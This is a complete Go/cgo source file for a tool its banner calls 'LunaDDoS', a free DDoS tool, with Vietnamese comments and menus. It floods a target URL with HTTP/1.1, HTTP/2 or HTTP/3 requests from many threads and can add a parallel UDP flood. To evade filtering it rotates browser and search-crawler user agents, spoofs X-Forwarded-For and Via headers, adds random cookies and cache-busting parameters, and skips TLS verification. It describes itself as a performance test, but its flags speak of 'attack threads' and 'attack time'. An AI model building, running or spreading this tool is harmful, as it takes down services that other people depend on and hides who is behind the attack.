package main

/*
#cgo CFLAGS: -O3 -Wall -march=armv8-a+crypto
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <stdint.h>

// Bộ sinh số ngẫu nhiên XORShift32 cực nhanh
// Tránh xung đột với rand() của Go và không cần lock
static inline uint32_t xorshift32(uint32_t *seed) {
	uint32_t x = *seed;
	x ^= x << 13;
	x ^= x >> 17;
	x ^= x << 5;
	*seed = x;
	return x;
}

// Hàm C để sinh một chuỗi ngẫu nhiên
// Sử dụng buffer được cấp phát sẵn để tránh overhead Go <-> C
// và cấp phát bộ nhớ lặp lại
void c_generate_random_payload(char *buffer, int length, uint32_t *seed) {
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    int charset_size = sizeof(charset) - 1;
    if (length <= 0) {
        if (buffer) buffer[0] = '\0';
        return;
    }
    if (length > 256) length = 256; // Giới hạn kích thước payload
    for (int i = 0; i < length; i++) {
        buffer[i] = charset[xorshift32(seed) % charset_size];
    }
    buffer[length] = '\0';
}

// Cấu trúc dữ liệu để sinh payload dạng key-value
typedef struct {
    char key[64];
    char value[257];
} CgoKeyValue;

// Hàm C để sinh một tập hợp key-value
void c_generate_form_payload(CgoKeyValue* data, int count, uint32_t *seed) {
    if (count > 4) count = 4; // Giới hạn 4 cặp key-value
    for (int i = 0; i < count; i++) {
        // Sinh key
        int key_len = (xorshift32(seed) % 10) + 5;
        c_generate_random_payload(data[i].key, key_len, seed);
        // Sinh value
        int value_len = (xorshift32(seed) % 200) + 50;
        c_generate_random_payload(data[i].value, value_len, seed);
    }
}
*/
import "C"

import (
	"context"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"

	"github.com/quic-go/quic-go/http3"
	"golang.org/x/net/http2"
)

// --- Global Variables and Constants ---

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
	"Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
	"Googlebot/2.1 (+http://www.google.com/bot.html)",
	"Bingbot/2.0 (+http://www.bing.com/bingbot.htm)",
	"curl/8.5.0",
	"PostmanRuntime/7.36.1",
	"Opera/9.80 (Windows NT 6.1; WOW64) Presto/2.12.388 Version/12.16",
	"Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
}
var referers = []string{
	"https://www.google.com/",
	"https://www.bing.com/",
	"https://www.facebook.com/",
	"https://t.co/",
	"http://googleusercontent.com/",
	"https://l.facebook.com/",
	"https://news.ycombinator.com/",
	"https://www.reddit.com/",
	"https://duckduckgo.com/",
	"https://search.yahoo.com/",
	"https://www.youtube.com/",
}
var acceptLanguages = []string{
	"en-US,en;q=0.9", "vi-VN,vi;q=0.9", "en-GB,en;q=0.8", "fr-FR,fr;q=0.9", "de-DE,de;q=0.9", "ja-JP,ja;q=0.9", "ko-KR,ko;q=0.9",
	"zh-CN,zh;q=0.9", "es-ES,es;q=0.9",
}
var secCHUA = []string{
	`"Not A(Brand";v="99", "Google Chrome";v="121", "Chromium";v="121"`,
	`"Firefox";v="121"`,
	`"Safari";v="17", "AppleWebKit";v="605.1.15"`,
	`"Brave";v="121"`,
	`"Microsoft Edge";v="121"`,
}
var secCHUAMobile = []string{"?0", "?1"}
var secCHUAPlatform = []string{`"Windows"`, `"macOS"`, `"Linux"`, `"Android"`, `"iOS"`}

var totalSent uint64
var totalSuccess uint64
var totalFailed uint64

// --- HTTP Client and Transport Management ---

// clientManager quản lý một pool các http.Client để xử lý lỗi giao thức.
type clientManager struct {
	mu      sync.Mutex
	client  *http.Client
	version string
	threads int
	browser bool
}

func newClientManager(version string, threads int, browserMode bool) *clientManager {
	cm := &clientManager{
		version: version,
		threads: threads,
		browser: browserMode,
	}
	cm.createClient()
	return cm
}

func (cm *clientManager) createClient() {
	cm.mu.Lock()
	defer cm.mu.Unlock()

	tlsConfig := &tls.Config{
		InsecureSkipVerify: true,
	}

	dialer := &net.Dialer{
		Timeout:   5 * time.Second,
		KeepAlive: 90 * time.Second,
	}

	client := &http.Client{
		Timeout: 15 * time.Second,
	}
	// Chế độ mô phỏng trình duyệt có cookie jar và xử lý redirect
	if cm.browser {
		jar, _ := cookiejar.New(nil)
		client.Jar = jar
		client.CheckRedirect = nil // Để http.Client tự động xử lý redirect
	} else {
		// Chế độ mặc định không tự động xử lý redirect
		client.CheckRedirect = func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}
	}

	switch cm.version {
	case "1.1":
		transport := &http.Transport{
			Proxy: http.ProxyFromEnvironment,
			DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
				return dialer.DialContext(ctx, network, addr)
			},
			MaxIdleConns:          cm.threads * 2,
			MaxIdleConnsPerHost:   cm.threads,
			IdleConnTimeout:       90 * time.Second,
			TLSClientConfig:       tlsConfig,
			ForceAttemptHTTP2:     false,
			DisableCompression:    true,
			TLSHandshakeTimeout:   10 * time.Second,
			ResponseHeaderTimeout: 10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
		}
		client.Transport = transport
	case "2":
		transport := &http2.Transport{
			AllowHTTP:          false,
			DisableCompression: true,
			TLSClientConfig:    tlsConfig,
			ReadIdleTimeout:    90 * time.Second,
			PingTimeout:        10 * time.Second,
			MaxHeaderListSize:  16 * 1024,
		}
		client.Transport = transport
	case "3":
		transport := &http3.Transport{
			TLSClientConfig: tlsConfig,
		}
		client.Transport = transport
	default:
		// Mặc định HTTP/1.1
		transport := &http.Transport{
			Proxy: http.ProxyFromEnvironment,
			DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
				return dialer.DialContext(ctx, network, addr)
			},
			MaxIdleConns:          cm.threads * 2,
			MaxIdleConnsPerHost:   cm.threads,
			IdleConnTimeout:       90 * time.Second,
			TLSClientConfig:       tlsConfig,
			ForceAttemptHTTP2:     false,
			DisableCompression:    true,
			TLSHandshakeTimeout:   10 * time.Second,
			ResponseHeaderTimeout: 10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
		}
		client.Transport = transport
	}
	cm.client = client
}

func (cm *clientManager) getClient() *http.Client {
	cm.mu.Lock()
	defer cm.mu.Unlock()
	return cm.client
}

// invalidateClient tái tạo lại client khi có lỗi nghiêm trọng
func (cm *clientManager) invalidateClient() {
	cm.mu.Lock()
	defer cm.mu.Unlock()
	if cm.client != nil {
		if tr, ok := cm.client.Transport.(*http.Transport); ok {
			tr.CloseIdleConnections()
		}
		if tr2, ok := cm.client.Transport.(*http2.Transport); ok {
			tr2.CloseIdleConnections()
		}
	}
	cm.createClient()
}

// --- Worker Pool and Request Logic ---

// RequestTask dùng để truyền dữ liệu giữa các goroutine một cách hiệu quả
type RequestTask struct {
	wg      *sync.WaitGroup
	url     string
	method  string
	isTurbo bool
	stop    <-chan struct{}
}

// worker là goroutine đảm nhận việc gửi request
// Nó được tối ưu hóa để tái sử dụng tài nguyên
func worker(id int, tasks <-chan RequestTask, cm *clientManager, payloadBuffer *C.char) {
	// Sử dụng một seed riêng cho mỗi worker để tránh tranh chấp
	seed := C.uint32_t(time.Now().UnixNano() + int64(id))

	for task := range tasks {
		select {
		case <-task.stop:
			task.wg.Done()
			continue
		default:
			if task.isTurbo {
				sendTurboRequest(cm, task.url, task.method)
			} else {
				sendRequest(cm, task.url, task.method, payloadBuffer, &seed)
			}
			task.wg.Done()
		}
	}
}

// sendRequest chứa logic chính để tạo và gửi request
func sendRequest(cm *clientManager, baseURL string, httpMethod string, payloadBuffer *C.char, seed *C.uint32_t) {
	// Sinh payload bằng CGO để tăng tốc
	payloadLength := C.int(C.xorshift32(seed)%200 + 50)
	C.c_generate_random_payload(payloadBuffer, payloadLength, seed)
	goPayload := C.GoString(payloadBuffer)
	_ = goPayload

	// Sử dụng strings.Builder để ghép chuỗi URL và query param hiệu quả hơn
	var fullURLBuilder strings.Builder
	fullURLBuilder.WriteString(baseURL)
	if strings.Contains(baseURL, "?") {
		fullURLBuilder.WriteString("&_rand=")
	} else {
		fullURLBuilder.WriteString("?_rand=")
	}
	fmt.Fprintf(&fullURLBuilder, "%d", C.xorshift32(seed))
	fullURL := fullURLBuilder.String()

	var reqBody io.Reader
	contentType := ""

	if httpMethod == "POST" {
		// Sinh form data bằng CGO
		var data [4]C.CgoKeyValue
		C.c_generate_form_payload(&data[0], 4, seed)

		var formDataBuilder strings.Builder
		for i := 0; i < 4; i++ {
			if i > 0 {
				formDataBuilder.WriteString("&")
			}
			formDataBuilder.WriteString(url.QueryEscape(C.GoString(&data[i].key[0])))
			formDataBuilder.WriteString("=")
			formDataBuilder.WriteString(url.QueryEscape(C.GoString(&data[i].value[0])))
		}

		reqBody = strings.NewReader(formDataBuilder.String())
		contentType = "application/x-www-form-urlencoded"
	}

	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	req, err := http.NewRequestWithContext(ctx, httpMethod, fullURL, reqBody)
	if err != nil {
		cancel()
		atomic.AddUint64(&totalFailed, 1)
		return
	}

	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}

	// Random hóa header để giống người dùng thật
	req.Header.Set("User-Agent", userAgents[C.xorshift32(seed)%C.uint32_t(len(userAgents))])
	req.Header.Set("Referer", referers[C.xorshift32(seed)%C.uint32_t(len(referers))])
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7")
	req.Header.Set("Accept-Language", acceptLanguages[C.xorshift32(seed)%C.uint32_t(len(acceptLanguages))])
	req.Header.Set("Accept-Encoding", "gzip, deflate, br")
	req.Header.Set("X-Forwarded-For", fmt.Sprintf("%d.%d.%d.%d", C.xorshift32(seed)%255, C.xorshift32(seed)%255, C.xorshift32(seed)%255, C.xorshift32(seed)%255))
	req.Header.Set("Connection", "keep-alive")
	req.Header.Set("Upgrade-Insecure-Requests", "1")
	req.Header.Set("Origin", baseURL)
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")

	if C.xorshift32(seed)%100 < 70 {
		req.Header.Set("Sec-CH-UA", secCHUA[C.xorshift32(seed)%C.uint32_t(len(secCHUA))])
		req.Header.Set("Sec-CH-UA-Mobile", secCHUAMobile[C.xorshift32(seed)%C.uint32_t(len(secCHUAMobile))])
		req.Header.Set("Sec-CH-UA-Platform", secCHUAPlatform[C.xorshift32(seed)%C.uint32_t(len(secCHUAPlatform))])
		req.Header.Set("Sec-Fetch-Dest", "document")
		req.Header.Set("Sec-Fetch-Mode", "navigate")
		req.Header.Set("Sec-Fetch-Site", "none")
		req.Header.Set("TE", "trailers")
		req.Header.Set("Priority", "u=0, i")
	}
	if C.xorshift32(seed)%100 < 10 {
		req.Header.Set("Via", fmt.Sprintf("1.1 proxy-%d.example.com (Squid/3.5.27)", C.xorshift32(seed)%100))
	}
	if C.xorshift32(seed)%100 < 5 { // Thêm cookie ngẫu nhiên
		cookieLength := C.int(C.xorshift32(seed)%16 + 8)
		C.c_generate_random_payload(payloadBuffer, cookieLength, seed)
		sessionID := C.GoString(payloadBuffer)

		cookieLength = C.int(C.xorshift32(seed)%8 + 4)
		C.c_generate_random_payload(payloadBuffer, cookieLength, seed)
		theme := C.GoString(payloadBuffer)

		req.Header.Set("Cookie", fmt.Sprintf("session_id=%s; theme=%s", sessionID, theme))
	}

	resp, err := cm.getClient().Do(req)
	cancel()

	if err == nil {
		if resp.StatusCode >= 200 && resp.StatusCode < 300 {
			atomic.AddUint64(&totalSuccess, 1)
		} else {
			atomic.AddUint64(&totalFailed, 1)
		}
		// Đọc và đóng body ngay lập tức để tái sử dụng kết nối
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	} else {
		if strings.Contains(err.Error(), "protocol error") {
			cm.invalidateClient()
		}
		atomic.AddUint64(&totalFailed, 1)
	}

	atomic.AddUint64(&totalSent, 1)
}

// sendTurboRequest gửi request HTTP/2 tối giản nhất
func sendTurboRequest(cm *clientManager, baseURL string, httpMethod string) {
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	req, err := http.NewRequestWithContext(ctx, httpMethod, baseURL, nil)
	if err != nil {
		cancel()
		atomic.AddUint64(&totalFailed, 1)
		atomic.AddUint64(&totalSent, 1)
		return
	}

	// Trong Turbo Mode, chỉ giữ lại các header cần thiết nhất
	req.Header.Set("Connection", "keep-alive")

	resp, err := cm.getClient().Do(req)
	cancel()

	if err == nil {
		if resp.StatusCode >= 200 && resp.StatusCode < 300 {
			atomic.AddUint64(&totalSuccess, 1)
		} else {
			atomic.AddUint64(&totalFailed, 1)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	} else {
		if strings.Contains(err.Error(), "protocol error") {
			cm.invalidateClient()
		}
		atomic.AddUint64(&totalFailed, 1)
	}

	atomic.AddUint64(&totalSent, 1)
}

// handleUDP gửi request UDP
func handleUDP(addr string, wg *sync.WaitGroup, stopChan <-chan struct{}) {
	defer wg.Done()

	conn, err := net.Dial("udp", addr)
	if err != nil {
		log.Printf("Lỗi kết nối UDP: %v\n", err)
		return
	}
	defer conn.Close()

	payload := []byte(strings.Repeat("A", 1024)) // 1KB payload
	for {
		select {
		case <-stopChan:
			return
		default:
			_, err := conn.Write(payload)
			if err != nil {
				atomic.AddUint64(&totalFailed, 1)
			} else {
				atomic.AddUint64(&totalSuccess, 1)
			}
			atomic.AddUint64(&totalSent, 1)
			time.Sleep(1 * time.Millisecond) // Đợi chút để tránh tràn bộ đệm
		}
	}
}

// --- UI and Menu Logic ---

// printTypingEffect in ra chuỗi với hiệu ứng gõ chữ
func printTypingEffect(s string, delay time.Duration) {
	for _, r := range s {
		fmt.Printf("%c", r)
		time.Sleep(delay)
	}
}

// printBanner hiển thị banner đẹp mắt
func printBanner() {
	fmt.Println("\033[1;36m")
	printTypingEffect(` ʟᴜɴᴀᴅᴅᴏꜱ  •  ꜱᴇʀᴠɪɴɢ: @Huuphuccccc  ➵  ᴇxᴘɪʀʏ  :  ɴᴇᴠᴇʀ

                                   ╦  ╦ ╦╔╗╔╔═╗╦═╗
                                   ║  ║ ║║║║╠═╣╠╦╝
                                   ╩═╝╚═╝╝╚╝╩ ╩╩╚═ 𝓵𝓾𝓷𝓪𝓭𝓭𝓸𝓼
                             ⏾⋆.˚ 𝓑𝓮𝓼𝓽 𝓯𝓻𝓮𝓮 𝓭𝓭𝓸𝓼 𝓽𝓸𝓸𝓵   ⏾⋆.˚
                         ╔═══════════════════════════════════╗
                         ‖ ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ʟᴜɴᴀᴅᴅᴏꜱ, ʙʏ ʜᴜᴜᴘʜᴜᴄᴄᴄᴄ ‖
                         ‖                                  ‖
                         ╚═══════════════════════════════════╝

                       ⏾⋆.˚ 𝓙𝓸𝓲𝓷  𝓽.𝓶𝓮/@Cailonmamayyi ⏾⋆.˚
                       ╔═══════════════════════════════════════╗
                       ‖   ᴄᴏᴘʏʀɪɢʜᴛ © 2025 ʀɪɢʜᴛꜱ ʀᴇꜱᴇʀᴠᴇᴅ    ‖
                       ╚═══════════════════════════════════════╝  `, 1*time.Millisecond)
	fmt.Println("\n         \033[1;31m\033[0m")
	fmt.Println("         \033[1;34m\033[0m")
	fmt.Println(" \033[0m")
	fmt.Println()
}

// printHelpMenu hiển thị menu trợ giúp tùy chỉnh
func printHelpMenu() {
	// Xóa màn hình Termux
	fmt.Print("\033[2J\033[H")

	printBanner()
	time.Sleep(500 * time.Millisecond)

	fmt.Println("\n" + `  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _ `)
	printTypingEffect("\n\033[1;32m   ⚡️ CÁC TÙY CHỌN SỬ DỤNG ⚡️ \033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;36m   ----------------------------------------------\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -url <URL>           \033[0m\033[0;35mURL mục tiêu (Bắt buộc)\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -threads <số luồng>  \033[0m\033[0;35mSố luồng tấn công, mặc định 50\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -duration <giây>     \033[0m\033[0;35mThời gian tấn công, mặc định 60s\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -version <1.1|2|3>   \033[0m\033[0;35mPhiên bản HTTP, mặc định 1.1\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -method <GET|POST>   \033[0m\033[0;35mPhương thức HTTP, mặc định GET\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;36m   ----------------------------------------------\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;32m   🌀 CÁC CHẾ ĐỘ MÔ PHỎNG 🌀 \033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;36m   ----------------------------------------------\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -keep-alive          \033[0m\033[0;35mMô phỏng slow client, giữ kết nối lâu\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -burst               \033[0m\033[0;35mMô phỏng burst mode, gửi request liên tục\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -browser             \033[0m\033[0;35mGiả lập trình duyệt (session, redirect)\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -udp                 \033[0m\033[0;35mKiểm tra tải network tầng thấp (UDP)\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;37m   -turbo               \033[0m\033[0;35mChế độ Turbo (HTTP/2 tối giản nhất)\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;36m   ----------------------------------------------\033[0m", 5*time.Millisecond)
	printTypingEffect("\n\033[1;33m   💡 Ví dụ: \033[0m", 5*time.Millisecond)
	printTypingEffect("\n   \033[1;34mgo run . -url https://example.com -threads 500 -duration 120 -version 2 -browser\033[0m", 5*time.Millisecond)
	printTypingEffect("\n   \033[1;34mgo run . -url example.com -threads 100 -duration 60 -udp\033[0m", 5*time.Millisecond)
	printTypingEffect("\n   \033[1;34mgo run . -url https://example.com -threads 1000 -duration 120 -version 2 -turbo\033[0m", 5*time.Millisecond)
	fmt.Println("\n" + `  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _ `)
	fmt.Println("\033[0m")
}

func main() {
	runtime.GOMAXPROCS(runtime.NumCPU())

	var targetURL string
	var numThreads int
	var duration int
	var httpVersion string
	var httpMethod string
	var keepAlive bool
	var burst bool
	var browser bool
	var udpMode bool
	var turboMode bool // Thêm flag cho Turbo Mode
	var help bool

	flag.StringVar(&targetURL, "url", "", "URL mục tiêu để tấn công (ví dụ: https://example.com)")
	flag.IntVar(&numThreads, "threads", 50, "Số luồng (goroutine) sẽ chạy")
	flag.IntVar(&duration, "duration", 60, "Thời gian chạy của bài test, tính bằng giây")
	flag.StringVar(&httpVersion, "version", "1.1", "Phiên bản HTTP (1.1, 2, 3)")
	flag.StringVar(&httpMethod, "method", "GET", "Phương thức HTTP (GET, POST, HEAD)")
	flag.BoolVar(&keepAlive, "keep-alive", false, "Chế độ giữ kết nối lâu")
	flag.BoolVar(&burst, "burst", false, "Chế độ gửi nhiều request ngắn liên tục")
	flag.BoolVar(&browser, "browser", false, "Chế độ giả lập trình duyệt (giữ session, follow redirect)")
	flag.BoolVar(&udpMode, "udp", false, "Chế độ song song UDP/TCP")
	flag.BoolVar(&turboMode, "turbo", false, "Chế độ Turbo HTTP/2, request tối giản")
	flag.BoolVar(&help, "h", false, "Hiển thị menu trợ giúp và các tùy chọn")
	
	// Vô hiệu hóa menu trợ giúp mặc định
	flag.Usage = func() {
		printHelpMenu()
	}

	flag.Parse()

	// Nếu người dùng yêu cầu -h, in menu và thoát
	if help {
		printHelpMenu()
		os.Exit(0)
	}

	if targetURL == "" {
		fmt.Println("\033[1;31m❌ Lỗi: Thiếu tham số -url. Sử dụng -h để xem trợ giúp.\033[0m")
		os.Exit(1)
	}

	// Xóa màn hình trước khi bắt đầu
	fmt.Print("\033[2J\033[H")
	printBanner()

	targetURL = strings.TrimRight(targetURL, "/")
	httpVersion = strings.TrimSpace(httpVersion)
	httpMethod = strings.ToUpper(strings.TrimSpace(httpMethod))

	validMethods := map[string]bool{"GET": true, "POST": true, "HEAD": true}
	if !validMethods[httpMethod] {
		fmt.Printf("\033[1;33m⚠️  Phương thức HTTP không hợp lệ '%s'. Mặc định là GET.\033[0m\n", httpMethod)
		httpMethod = "GET"
	}

	validVersions := map[string]bool{"1.1": true, "2": true, "3": true}
	if !validVersions[httpVersion] {
		fmt.Printf("\033[1;33m⚠️  Phiên bản HTTP không hợp lệ '%s'. Mặc định là 1.1.\033[0m\n", httpVersion)
		httpVersion = "1.1"
	}
	
	if turboMode && httpVersion != "2" {
		fmt.Printf("\033[1;33m⚠️  Chế độ Turbo chỉ hỗ trợ HTTP/2. Tự động chuyển version về 2.\033[0m\n")
		httpVersion = "2"
	}
	if turboMode && httpMethod != "GET" {
		fmt.Printf("\033[1;33m⚠️  Chế độ Turbo chỉ hỗ trợ phương thức GET. Tự động chuyển method về GET.\033[0m\n")
		httpMethod = "GET"
	}


	if !strings.HasPrefix(targetURL, "http://") && !strings.HasPrefix(targetURL, "https://") {
		fmt.Printf("\033[1;34mℹ️  URL không có schema. Tự động thêm 'https://'.\033[0m\n")
		targetURL = "https://" + targetURL
	}
	
	// Hiển thị trạng thái các chế độ
	fmt.Println("\n" + `  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _ `)
	fmt.Printf("\n\033[1;32m   ⚡️ BẮT ĐẦU KIỂM TRA HIỆU NĂNG ⚡️ \033[0m\n")
	fmt.Printf("   \033[1;36m🔗 URL: \033[0m\033[1;37m%s\033[0m\n", targetURL)
	fmt.Printf("   \033[1;36m⚙️ Cấu hình: \033[0m\033[1;37m%d luồng | %d giây | HTTP/%s | %s\033[0m\n",
		numThreads, duration, httpVersion, httpMethod)
	fmt.Printf("   \033[1;36m🎯 Chế độ: \033[0m\033[1;37mKeep-Alive: %v, Burst: %v, Browser: %v, UDP: %v, Turbo: %v\033[0m\n",
		keepAlive, burst, browser, udpMode, turboMode)
	fmt.Printf("   \033[1;36m🚀 GOMAXPROCS: \033[0m\033[1;37m%d CPU\033[0m\n", runtime.GOMAXPROCS(0))
	fmt.Println("   \033[1;33m💡 Nhấn Ctrl+C để dừng sớm.\033[0m")
	fmt.Println(`  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _ ` + "\n")

	stopChan := make(chan struct{})
	tasks := make(chan RequestTask, numThreads*2)

	var wg sync.WaitGroup

	// Tạo và quản lý http client
	clientManager := newClientManager(httpVersion, numThreads, browser)

	// Khởi tạo worker pool với buffer C.char riêng cho mỗi worker
	payloadBuffers := make([]*C.char, numThreads)
	for i := 0; i < numThreads; i++ {
		payloadBuffers[i] = (*C.char)(C.malloc(257)) // Giới hạn buffer payload tối đa 256 byte
		go worker(i, tasks, clientManager, payloadBuffers[i])
	}
	defer func() {
		for _, buf := range payloadBuffers {
			C.free(unsafe.Pointer(buf))
		}
	}()

	// Goroutine để gửi task liên tục
	go func() {
		for {
			select {
			case <-stopChan:
				close(tasks)
				return
			default:
				wg.Add(1)
				tasks <- RequestTask{
					wg:      &wg,
					url:     targetURL,
					method:  httpMethod,
					isTurbo: turboMode, // Gửi trạng thái Turbo Mode vào task
					stop:    stopChan,
				}
				if keepAlive {
					// Chế độ giữ kết nối lâu
					time.Sleep(50 * time.Millisecond)
				}
				if !burst && !keepAlive && !turboMode {
					time.Sleep(1 * time.Millisecond) // Độ trễ nhỏ giữa các request
				}
			}
		}
	}()

	// Chạy chế độ UDP song song
	if udpMode {
		u, err := url.Parse(targetURL)
		if err == nil {
			udpAddr := fmt.Sprintf("%s:%s", u.Hostname(), u.Port())
			if u.Port() == "" {
				udpAddr = fmt.Sprintf("%s:80", u.Hostname())
			}
			go func() {
				for i := 0; i < numThreads; i++ {
					wg.Add(1)
					go handleUDP(udpAddr, &wg, stopChan)
				}
			}()
		} else {
			fmt.Printf("\033[1;31m❌ Lỗi: URL không hợp lệ để chạy chế độ UDP: %v\033[0m\n", err)
		}
	}

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)

	// Goroutine để in thống kê
	go func() {
		startTime := time.Now()
		lastSentCount := uint64(0)
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()

		fmt.Printf("\n\033[1;35m📊 %-16s | %-12s | %-12s | %-15s | %s\033[0m\n",
			"Thời gian", "Tổng Req.", "Thành công", "Thất bại (%)", "Tốc độ (req/s)")
		fmt.Println("----------------------------------------------------------------------------------")

		for {
			select {
			case <-stopChan:
				return
			case <-ticker.C:
				currentSent := atomic.LoadUint64(&totalSent)
				currentSuccess := atomic.LoadUint64(&totalSuccess)
				currentFailed := atomic.LoadUint64(&totalFailed)
				elapsed := time.Since(startTime).Seconds()

				speed := float64(currentSent-lastSentCount) / 1.0
				lastSentCount = currentSent

				var errorRate float64
				if currentSent > 0 {
					errorRate = float64(currentFailed) / float64(currentSent) * 100
				} else {
					errorRate = 0.0
				}
				
				statusColor := "\033[1;32m" // Xanh lá cây cho tốc độ tốt
				if speed < 100 {
					statusColor = "\033[1;33m" // Vàng nếu tốc độ thấp
				}
				if errorRate > 5 {
					statusColor = "\033[1;31m" // Đỏ nếu tỷ lệ lỗi cao
				}

				fmt.Printf("\033[K\r\033[1;36m%-16s\033[0m | \033[1;37m%-12d\033[0m | \033[1;32m%-12d\033[0m | \033[1;31m%-15s\033[0m | %s%.2f\033[0m",
					fmt.Sprintf("🕒 %.0f/%d s", elapsed, duration),
					currentSent,
					currentSuccess,
					fmt.Sprintf("%d (%.2f%%)", currentFailed, errorRate),
					statusColor, speed,
				)
			}
		}
	}()

	select {
	case <-time.After(time.Duration(duration) * time.Second):
	case <-sigChan:
		fmt.Println("\n\n\033[1;33m⚠️  Đã nhận tín hiệu Ctrl+C. Đang dừng công cụ...\033[0m")
	}

	close(stopChan)
	wg.Wait()
	// Tắt tasks channel để worker pool dừng
	close(tasks)

	fmt.Printf("\n\n\033[1;35m🎉 %-16s | %-12s | %-12s | %-15s | %s\033[0m\n",
		"Thời gian chạy", "Tổng Req.", "Thành công", "Thất bại", "Tốc độ TB (req/s)")
	fmt.Println("----------------------------------------------------------------------------------")

	finalTotal := atomic.LoadUint64(&totalSent)
	finalSuccess := atomic.LoadUint64(&totalSuccess)
	finalFailed := atomic.LoadUint64(&totalFailed)
	finalDuration := time.Duration(duration) * time.Second

	var avgSpeed float64
	if finalDuration.Seconds() > 0 {
		avgSpeed = float64(finalTotal) / finalDuration.Seconds()
	} else {
		avgSpeed = 0.0
	}

	finalErrorRate := float64(0)
	if finalTotal > 0 {
		finalErrorRate = float64(finalFailed) / float64(finalTotal) * 100
	}

	fmt.Printf("\033[1;36m%-16s\033[0m | \033[1;37m%-12d\033[0m | \033[1;32m%-12d\033[0m | \033[1;31m%-15s\033[0m | \033[1;33m%.2f\033[0m\n",
		fmt.Sprintf("⏰ %d giây", duration),
		finalTotal,
		finalSuccess,
		fmt.Sprintf("%d (%.2f%%)", finalFailed, finalErrorRate),
		avgSpeed,
	)

	fmt.Println("\n\033[1;32m✨ KIỂM TRA HIỆU NĂNG ĐÃ KẾT THÚC THÀNH CÔNG! ✨\033[0m")
	fmt.Println("\033[0m")
}



